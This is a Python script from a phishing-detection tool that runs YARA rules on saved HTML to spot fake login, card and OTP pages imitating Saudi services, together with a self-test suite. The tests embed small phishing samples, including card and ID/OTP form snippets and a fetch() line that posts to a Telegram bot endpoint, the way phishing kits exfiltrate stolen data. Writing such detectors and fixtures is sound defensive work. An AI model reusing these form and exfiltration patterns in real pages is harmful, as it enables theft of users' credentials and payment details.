# content.py: reads the HTML of a page (urlscan's copy, we never open the site)
# and runs our YARA rules on it (rules/radar_phishing.yar).
#
# Usage: python3 content.py test          -> check the rules on small made-up pages
#        python3 content.py page.html     -> run the rules on a saved HTML file
#
# Needs yara-python. On Ubuntu: sudo apt install python3-yara

import re
import sys

import yara

RULES = yara.compile(filepath="rules/radar_phishing.yar")


def read_entity_names():
    # Saudi entity names (Arabic phrases from titles.txt + brand names from services.txt).
    names = []
    for file_name in ["titles.txt", "services.txt"]:
        try:
            with open(file_name, encoding="utf-8") as file:
                names = names + [line.strip().lower() for line in file
                                 if line.strip() and not line.startswith("#") and len(line.strip()) >= 4]
        except FileNotFoundError:
            pass
    return names


def normalize_arabic(text):
    # أبشر / ابشر / إبشر are the same word for us: remove hamza forms, taa marbuta, alif maqsura, tashkeel.
    for old, new in [("أ", "ا"), ("إ", "ا"), ("آ", "ا"), ("ٱ", "ا"), ("ة", "ه"), ("ى", "ي"), ("ؤ", "و"), ("ئ", "ي"), ("ـ", "")]:
        text = text.replace(old, new)
    return "".join(ch for ch in text if not ("\u064b" <= ch <= "\u0652"))


ENTITY_NAMES = [normalize_arabic(name) for name in read_entity_names()]


# Sites where the login box belongs to the platform itself (Udemy Business, Jira ...).
# A company name there is a customer of the platform, so it is only weak evidence.
PLATFORM_LOGINS = ["udemy.com", "atlassian.net", "okta.com", "instructure.com"]


def name_pattern(name):
    # The name must be a WHOLE word: "jadwal" is not "jadwa" and "maharajah" is not "haraj".
    if re.search("[a-z]", name):
        # "stcbank" also matches "stc bank" and "stc-bank". "alrajhi" also matches "alrajhibank".
        letters = "[ _-]?".join(re.escape(ch) for ch in name if ch not in " _-")
        return re.compile("(?<![a-z0-9])" + letters + "(?:bank|ksa|sa|pay|app|online)?(?![a-z0-9])")
    # Arabic words may start with small joined words: و ب ل ال (بابشر، والراجحي).
    return re.compile("(?<![\u0621-\u064a])[وبلف]?(?:ال|لل)?" + re.escape(name) + "(?![\u0621-\u064a])")


NAME_PATTERNS = [(name, name_pattern(name)) for name in ENTITY_NAMES]


def visible_text(html):
    # Only what a visitor reads. Code, tags and links are removed, because the site's own
    # address inside a link used to count as "the page names the entity".
    text = re.sub(r"(?is)<(script|style|noscript)\b.*?</\1>", " ", html)
    text = re.sub(r"(?s)<!--.*?-->", " ", text)
    words = re.findall(r"""(?i)\b(?:alt|placeholder|aria-label)\s*=\s*["']([^"']+)["']""", text)
    text = re.sub(r"(?s)<[^>]+>", " ", text) + " " + " ".join(words)
    return re.sub(r"(?i)(?:https?://)?[a-z0-9-]+(?:\.[a-z0-9-]+)+(?:/\S*)?", " ", text)


def named_in(text):
    text = normalize_arabic(text.lower())
    return [name for name, pattern in NAME_PATTERNS if pattern.search(text)]


def scan_html(html, title="", domain=""):
    # Returns two lists: strong evidence and weak evidence (rule name + description).
    strong = []
    weak = []
    rules = {match.rule: match for match in RULES.match(data=html.encode("utf-8", errors="ignore"))}
    for rule, match in rules.items():
        text = rule + ": " + match.meta.get("description", "")
        if rule == "password_form":
            # A password box is normal on many sites. It is a fake login page (strong) when:
            #   1. the page TITLE names a Saudi entity, or
            #   2. the visible text names it, the page has another bait too,
            #      and a Latin name is also in the domain.
            # A name that is only in the visible text is weak.
            if not title:
                found = re.search(r"(?is)<title[^>]*>(.*?)</title>", html)
                title = found.group(1) if found else ""
            in_title = named_in(title)
            in_text = named_in(visible_text(html))
            platform = any(domain.endswith("." + host) for host in PLATFORM_LOGINS)
            in_both = [name for name in in_text if not re.search("[a-z]", name) or name in domain]
            if in_title and not platform:
                strong.append("fake login page: password form + '" + in_title[0] + "' in the title")
            elif in_both and len(rules) >= 2 and not platform:
                strong.append("fake login page: password form + '" + in_both[0] + "' in the text + another bait")
            elif in_title or in_text:
                weak.append("login page that mentions '" + (in_title + in_text)[0] + "'")
            else:
                weak.append(text)
            continue
        if match.meta.get("strength") == "strong":
            strong.append(text)
        else:
            weak.append(text)
    return strong, weak


# Small made-up pages, to check that each rule fires when it should and only then.
TESTS = [
    ("card form", '<form><input name="card_number"><input name="cvv"><input placeholder="MM/YY"></form>',
     ["card_form"]),
    ("telegram", "<script>fetch('https://api.telegram.org/bot123:abc/sendMessage?chat_id=1')</script>",
     ["telegram_exfil"]),
    ("id + otp", '<input placeholder="رقم الهوية"><input placeholder="رمز التحقق">',
     ["id_and_otp_form", "id_form"]),
    ("fee", "<p>ادفع رسوم التوصيل 12 ريال</p>", ["fee_bait"]),
    ("kit", "<form action='card.php'></form><a href='otp.php'>", ["kit_files"]),
    ("normal page", "<h1>Welcome</h1><p>Our shop sells coffee.</p>", []),
    ("login form", '<form><input type="password"></form>', ["password_form"]),
    ("apk", '<a href="/app/absher.apk">تحميل</a>', ["apk_download"]),
    ("refund", "<p>لديك مبلغ مسترد</p>", ["prize_refund_bait"]),
    ("suspend", "<p>سيتم إيقاف حسابك</p>", ["account_suspension_bait"]),
    ("investment", "<p>أرباح يومية مع أرامكو</p>", ["investment_bait"]),
    ("cvv text, no form", "<p>Never share your CVV with anyone.</p>", []),
]


def run_tests():
    failed = 0
    for name, html, expected in TESTS:
        found = sorted(match.rule for match in RULES.match(data=html.encode("utf-8")))
        ok = found == sorted(expected)
        if not ok:
            failed = failed + 1
        print("  ", "OK  " if ok else "FAIL", name.ljust(18), found)
    # The fake-login rule: does it give strong evidence when it should, and only then?
    box = '<form><input type="password"></form>'
    logins = [
        ("absher clone", "<title>تسجيل الدخول — أبشر</title>" + box, "absher-x.example", True),
        ("name with spaces", "<title>STC Bank login</title>" + box, "x.example", True),
        ("text + bait", "<title>Login</title><p>أبشر</p><p>ادفع رسوم التوصيل</p>" + box, "x.example", True),
        ("part of a word", "<title>Maharajah Support Desk</title>" + box, "maharajah.example", False),
        ("jadwal, not jadwa", "<title>jadwal</title>" + box, "jadwal.example", False),
        ("only in a link", "<title>Sign in</title><a href='https://webook.example/'>go</a>" + box, "webook.example", False),
        ("only in the text", "<title>Login</title><p>دورة أسهم أرامكو</p>" + box, "x.example", False),
        ("platform login", "<title>Stcbank | Udemy Business</title>" + box, "stcbank.udemy.com", False),
    ]
    for name, html, domain, expected in logins:
        strong, weak = scan_html(html, "", domain)
        ok = bool(strong) == expected
        if not ok:
            failed = failed + 1
        print("  ", "OK  " if ok else "FAIL", name.ljust(18), strong or weak)
    print("Failed:", failed, "of", len(TESTS) + len(logins))


def main():
    if len(sys.argv) >= 2 and sys.argv[1] == "test":
        run_tests()
    elif len(sys.argv) >= 2:
        with open(sys.argv[1], encoding="utf-8", errors="ignore") as file:
            strong, weak = scan_html(file.read())
        print("Strong:", strong)
        print("Weak:  ", weak)


if __name__ == "__main__":
    main()
